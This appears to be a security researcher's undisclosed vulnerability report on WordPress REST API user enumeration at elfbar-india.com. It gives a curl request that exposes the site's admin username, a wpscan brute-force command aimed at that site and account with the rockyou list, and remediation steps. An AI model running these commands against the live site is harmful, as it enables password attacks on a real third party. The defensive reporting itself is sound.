# WordPress User Enumeration - elfbar-india.com

## Summary

A WordPress REST API misconfiguration on `elfbar-india.com` exposes user information through the publicly accessible `/wp-json/wp/v2/users` endpoint. This allows unauthenticated attackers to enumerate valid usernames, enabling targeted brute-force and social engineering attacks.

**Vulnerable Endpoint:** `https://elfbar-india.com/wp-json/wp/v2/users`  
**Severity:** Medium (CVSS 5.3)  
**Status:** Discovered December 28, 2026

---

## Vulnerability Details

**Type:** Information Disclosure / User Enumeration  
**CWE:** CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)  
**OWASP:** A01:2021 – Broken Access Control

The WordPress REST API exposes user data without authentication. An attacker can enumerate valid usernames to conduct:
- Targeted brute-force attacks
- Social engineering / phishing campaigns  
- Account takeover attempts

---

## Proof of Concept

### Step 1: Access the vulnerable endpoint

```bash
curl https://elfbar-india.com/wp-json/wp/v2/users
```

### Step 2: Observe the response

```json
[
  {
    "id": 1,
    "name": "Indiaelfbar",
    "slug": "indiaelfbar",
    "link": "https://elfbar-india.com/author/indiaelfbar/",
    "description": "",
    ...
  }
]
```

**Exposed information:**
- Username: `indiaelfbar`
- User ID: `1` (likely admin account)
- Display name: `Indiaelfbar`
- Author archive URL

---

## Impact

An attacker can:

1. **Enumerate all valid usernames** on the WordPress site
2. **Identify admin accounts** (typically User ID 1)
3. **Launch targeted brute-force attacks** using tools like WPScan or Hydra:
   ```bash
   wpscan --url https://elfbar-india.com --username indiaelfbar --passwords rockyou.txt
   ```
4. **Conduct social engineering attacks** using the exposed usernames
5. **Combine with weak passwords** to compromise admin access

**Risk Level:** Medium - Significantly increases attack surface for WordPress sites

---

## Recommended Remediation

###Option 1: Disable User Enumeration via Plugin

Install and configure a security plugin:
- **Wordfence Security**
- **iThemes Security**
- **All In One WP Security**

Enable "Disable REST API User Enumeration"

### Option 2: Code-Based Fix (functions.php)

Add this to your theme's `functions.php`:

```php
// Disable WordPress REST API user enumeration
add_filter('rest_endpoints', function($endpoints) {
    if (isset($endpoints['/wp/v2/users'])) {
        unset($endpoints['/wp/v2/users']);
    }
    if (isset($endpoints['/wp/v2/users/(?P<id>[\d]+)'])) {
        unset($endpoints['/wp/v2/users/(?P<id>[\d]+)']);
    }
    return $endpoints;
});
```

### Option 3: .htaccess Rule

Add to `.htaccess`:

```apache
# Block REST API user enumeration
<IfModule mod_rewrite.c>
RewriteEngine On
RewriteCond %{REQUEST_URI} ^/wp-json/wp/v2/users [NC]
RewriteRule ^(.*)$ - [F,L]
</IfModule>
```

### Additional Recommendations

1. **Implement rate limiting** on login attempts
2. **Enable two-factor authentication** (2FA) for admin accounts
3. **Use strong passwords** (16+ characters, mixed case, numbers, symbols)
4. **Rename admin username** from default (`admin`, `administrator`)
5. **Keep WordPress core and plugins updated**

---

## References

- **CWE-200:** Exposure of Sensitive Information
- **OWASP API Security Top 10:** API3:2023 – Broken Object Property Level Authorization
- **WordPress Security:** https://wordpress.org/support/article/hardening-wordpress/

---

## Timeline

- **Discovered:** December 28, 2026
- **Reported:** Pending (awaiting contact information)
- **Status:** Not yet disclosed

---

**Note:** This vulnerability was discovered during ethical security research. No brute-force attacks were conducted, and no unauthorized access was attempted.
